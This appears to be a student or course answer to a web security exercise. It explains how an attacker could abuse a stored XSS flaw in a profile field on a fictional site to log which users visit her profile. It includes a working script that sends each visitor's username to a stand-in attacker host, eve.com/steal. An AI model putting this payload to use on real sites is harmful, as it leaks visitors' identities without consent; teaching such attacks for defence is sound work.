```markdown
# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the *about me* section to discover the usernames of users visiting her profile. Here's a step-by-step explanation:

1. **Inject Malicious JavaScript**: Eve can include a script in her *about me* section that sends a request to a server she controls whenever a user visits her profile. This script can be as simple as:
   ```html
   <script>
     var img = new Image();
     img.src = "http://eve.com/steal?username=" + encodeURIComponent(document.querySelector('.username').textContent);
   </script>
   ```
   This script assumes that the username is displayed in an element with the class `username`.

2. **Exfiltrate Data**: When a user visits Eve's profile, the script will execute and send a request to `http://eve.com/steal` with the username of the visiting user as a query parameter. Eve can log these requests on her server to collect the usernames.

3. **Bypass Same-Origin Policy**: The script uses an image (`<img>`) tag to send the request, which bypasses the same-origin policy. This is because image tags can load external resources without restrictions.

4. **Collect Usernames**: Eve can then analyze the logs on her server to see which usernames have visited her profile, violating the privacy policy of friendly.com.

This method allows Eve to discover the usernames of users visiting her profile by exploiting the XSS vulnerability in the *about me* section.
```
